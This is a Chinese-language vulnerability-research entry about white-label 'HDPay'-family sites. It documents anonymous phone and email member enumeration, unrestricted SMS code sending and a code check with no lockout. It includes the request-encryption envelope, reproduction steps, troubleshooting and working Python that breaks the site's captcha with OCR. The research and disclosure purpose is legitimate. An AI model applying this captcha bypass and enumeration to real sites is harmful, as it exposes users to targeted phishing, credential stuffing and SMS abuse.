# HDPay 系白标站移动端模块 /AnMjSjfe87：匿名会员存在性探测 + 短信码校验无锁定

> 通用化：`<HOST>` 为目标白标站主域；`<NS>` 为移动端模块命名空间（本例 `/AnMjSjfe87`，共 10 位随机字母数字，同一前端 bundle 里与 `/auth` 并列出现）；密钥与信封参数一律从目标本站 bundle 现取，**不要跨站套用**。

## 1. 结论

| # | 观察 | 含义 |
|---|---|---|
| A | `GET <NS>/captcha2Base64?key=<自造uuid>` → 200，4 帧 115x42 GIF，无 Set-Cookie、无答案字段 | 图形码与调用方自生成 key 绑定，可无限预取、可离线 OCR |
| B | `GET <NS>/register/reset/sendSmsCode/<phone>?code=<OCR>&key=<uuid>` → `{"code":500,"message":"会员不存在"}` | **匿名手机号会员存在性 oracle** |
| C | `GET <NS>/register/reset/sendEmailCode/<email>?code=<OCR>&key=<uuid>` → `{"code":500,"message":"会员不存在"}`；对照 `GET <NS>/register/send/emailCode/<email>` → 200 SUCCESS | 邮箱同样可枚举；reset 分支确实查会员库，不是通道关闭 |
| D | `GET <NS>/register/send/smsCode/<phone>?code=<OCR>&key=<uuid>` → `{"code":200,"message":"SUCCESS"}` | 匿名可向任意手机号真实下发短信码 |
| E | `GET <NS>/register/check/<account>/<code>` 连续 60+ 个错误码均 `{"code":500,"message":"验证码不正确"}`，无锁定/无次数上限/无 429；约 5 分钟后转「验证码已经不存在或者已经失效」 | 无失败锁定的 6 位码校验面，TTL ≈ 5 分钟 |

**边界（不要夸大）**：单 IP 在 5 分钟 TTL 内穷举 10^6 个 6 位码不可行，故本条不作账号接管定性；`/AnMjSjfe87` 与 `/auth` 是两条并列的匿名可达前缀，缺陷同源但接口集合不同。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | HDPay 系白标站（`/pc.html` 通常只有 iframe → `/index.html` + Vite bundle） |
| 能力 | 能从本站 bundle 取 `API_PUBLIC_KEY` / `API_PRIVATE_KEY` 与 app 客户端 Basic 凭据（取法见 kb#39485） |
| 凭据 | 无需账号 / Cookie / Token / 图形码 |
| 网络 | 该站经 mitm/记录代理会 502 或返回挑战页 → 必须 `trust_env=False` / `curl --noproxy '*'` 直连 |
| 工具 | python3 + requests + ddddocr + Pillow/numpy |
| 纪律 | 只探测不存在的号码 / 自控邮箱，避免向真实用户批量发码 |

## 3. 信封协议（服务端硬性要求，缺一即 403）

```http
POST https://<HOST>/api/<随机32位大写GUID>
Content-Type: application/json
reqid: <与明文内 reqid 相同的 GUID>
Authorization: Basic <REDACTED>        # bundle 内硬编码的 app 客户端凭据
encrypt-key: base64( RSA_PKCS1v15( API_PUBLIC_KEY, base64(aesKey) ) )

body: base64( AES-256-ECB-PKCS7( aesKey, 明文JSON ) )
```

明文 JSON：

```json
{"method":"GET","path":"<NS>/register/reset/sendSmsCode/13800009911","params":{"code":"<OCR码>","key":"<uuid>"}}
```

> 内层 method 恒为 GET，参数以 query 拼在 path 后；`params` 留空对象即可。
> 响应：整段 base64，按 RSA 私钥位长分块（本族常见 1024-bit = 128B）做 PKCS1_v1_5 解密，拼接后 urldecode（`+` 还原成 `%20`）。

## 4. 复现步骤

1. **取图形码**：内层 `GET <NS>/captcha2Base64?key=<uuid>` → `{"code":200,"message":"data:image/gif;base64,R0lGOD..."}`。
2. **离线 OCR**：见 §5。
3. **手机号存在性**：内层 `GET <NS>/register/reset/sendSmsCode/<未注册手机号>?code=<OCR>&key=<uuid>` → `{"code":500,"message":"会员不存在"}`。
4. **邮箱存在性 + 通道对照**：内层 `GET <NS>/register/reset/sendEmailCode/<自控邮箱>?code=<OCR>&key=<uuid>` → 同样「会员不存在」；再打 `GET <NS>/register/send/emailCode/<同邮箱>`（params `{"code":"0000","key":"test"}`）→ 200 SUCCESS，证明 reset 分支只是查库。
5. **发码 + 无锁定复核**：
   - `GET <NS>/register/send/smsCode/<手机号>?code=<OCR>&key=<uuid>` → `{"code":200,"message":"SUCCESS"}`
   - 反复 `GET <NS>/register/check/<手机号>/<6位码>`，每次换码（≥1s 间隔）→ 全部「验证码不正确」；60+ 次后仍无锁定/无 429
   - 约 5 分钟后同一账号 → 「验证码已经不存在或者已经失效」（TTL）

## 5. 图形码 OCR 要点

- 图为 **4 帧 115x42 GIF**，字符集为 4 位 `[0-9a-z]`（出现大写或长度≠4 视为识别失败）。
- 稳定做法：拆帧 → numpy 逐像素**中值帧**（备选 p70 分位帧）→ `MedianFilter(3)` → `ddddocr(show_ad=False)` 与 `beta=True` 各跑一次 → 4 字符**逐位置多数票**。
- 失败就**换新 key 重来**，不要在同一 key 上试候选（同 key 有错误次数限制）。

```python
import base64, io, uuid
import numpy as np, requests, ddddocr
from PIL import Image, ImageSequence, ImageFilter

S = requests.Session(); S.trust_env = False          # 禁用系统代理，否则拿不到真响应
H = "https://<HOST>"
UA = {"User-Agent": "<桌面浏览器 UA>"}

def get_captcha():
    k = str(uuid.uuid4()).upper()
    r = S.get(f"{H}/<NS>/captcha2Base64", params={"key": k}, headers=UA, timeout=20, verify=False)
    return k, base64.b64decode(r.json()["message"].split("base64,", 1)[1].strip().strip('"'))

def ocr(gif_bytes):
    im = Image.open(io.BytesIO(gif_bytes))
    fs = np.array([np.array(f.convert("L"), dtype=np.uint8) for f in ImageSequence.Iterator(im)])
    imgs = []
    if fs.shape[0] >= 2:
        imgs.append(np.median(fs, axis=0).astype(np.uint8))
        imgs.append(np.percentile(fs, 70, axis=0).astype(np.uint8))
    outs = []
    for a in imgs:
        p = Image.fromarray(a).filter(ImageFilter.MedianFilter(3))
        buf = io.BytesIO(); p.save(buf, format="PNG")
        for beta in (False, True):
            o = ddddocr.DdddOcr(show_ad=False, beta=beta)
            outs.append(o.classification(buf.getvalue()).strip())
    outs = [o for o in outs if len(o) == 4]
    if not outs:
        return ""
    return max(set(outs), key=lambda s: sum(1 for o in outs
               if sum(a == b for a, b in zip(s, o)) >= 3))
```

## 6. 判据表

| 观察 | 结论 |
|---|---|
| captcha2Base64 200 + 无 Set-Cookie + key 由客户端传 | 图形码与会话解耦，可离线 OCR |
| reset/sendSmsCode 未注册号 → 「会员不存在」 | 匿名手机号存在性 oracle 成立 |
| reset/sendEmailCode → 「会员不存在」，而 send/emailCode → SUCCESS | 邮箱同源 oracle，且证明 reset 分支确实查库 |
| send/smsCode → SUCCESS | 匿名可对任意手机号真实发码 |
| check 连 60+ 次错码无锁定、无 429 | 无失败锁定的 6 位码校验面 |
| 约 5 分钟后转「验证码已经不存在或者已经失效」 | 码 TTL ≈ 5 分钟 |
| check 返回统一文案 / reset 通道对所有号都 SUCCESS | 该站已修复，结论不成立 |

## 7. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 `H5非法请求` / `错误请求-10` | 没带信封；AES 用了 CBC/带 IV（必须 ECB）；`encrypt-key` 传了 hex 而非 base64 |
| 502 / TLS EOF / 000 | 走了系统代理 → `proxies=None` / `trust_env=False` / `curl --noproxy '*'` |
| 200 但 body 是 HTML | bundle hash 过期打到 SPA 兜底，回 `/index.html` 重取真实文件名 |
| 解密乱码 / 全是哨兵 | 密钥已轮换（每站现取）或分块长度写死 128 而非 `PRIV.size_in_bytes()` |
| 图形码一直被拒 | 换新 key 重来；先用 ddddocr 单帧 top1 校准帧拆分实现 |
| reset 通道对所有号都返回同一态 | 该前缀/接口未做会员查库，换回 `/auth` 前缀或 send 通道另找 oracle |

## 8. 与已有条目的差异（避免重复劳动）

- **kb#39523**：同主机的 `/auth/register/check/{account}/{code}` 无尝试次数限制（email 侧）。本条是**移动端前缀 `/AnMjSjfe87`** 的同款 check，并补上 `reset` 通道的**会员存在性**判定。
- **kb#39723**：365 系**明文 `/auth/*` 变体**的 captcha2Base64 + reset/sendSmsCode 存在性 oracle。本条证明该 oracle 在 **`/api/<GUID>` 信封变体 + `/AnMjSjfe87` 前缀**下同样成立（phone 与 email 双通道）。
- **kb#39527**：信封变体 `/auth/register/send/smsCode` 的图形码 OCR + 无次数上限 + 按手机号限频（短信轰炸）。本条未复测限频，结论不冲突。
- **kb#39495 / kb#39664**：同站 `/auth` 的邮件发码缺图形码、`/auth` 与 `/AnMjSjfe87` 的遗留 login 账号状态 oracle。

## 9. 影响与升级路径

- 直接可做：匿名判定任意手机号/邮箱是否为本平台会员（可用于精准社会工程、撞库目标筛选）；可脚本化过图形码驱动全部发码/注册/重置端点。
- 约束：6 位码熵 + ~5 分钟 TTL + 单 IP 吞吐，决定单 IP 不可行；分布式 IP 在 TTL 窗口内理论可行，须另行授权评估。
- 升级：若 reset 通道对已注册号真实发码且 check 无锁定，可与弱口令/口令 oracle 组合；涉及真实用户发码与写操作须单独授权。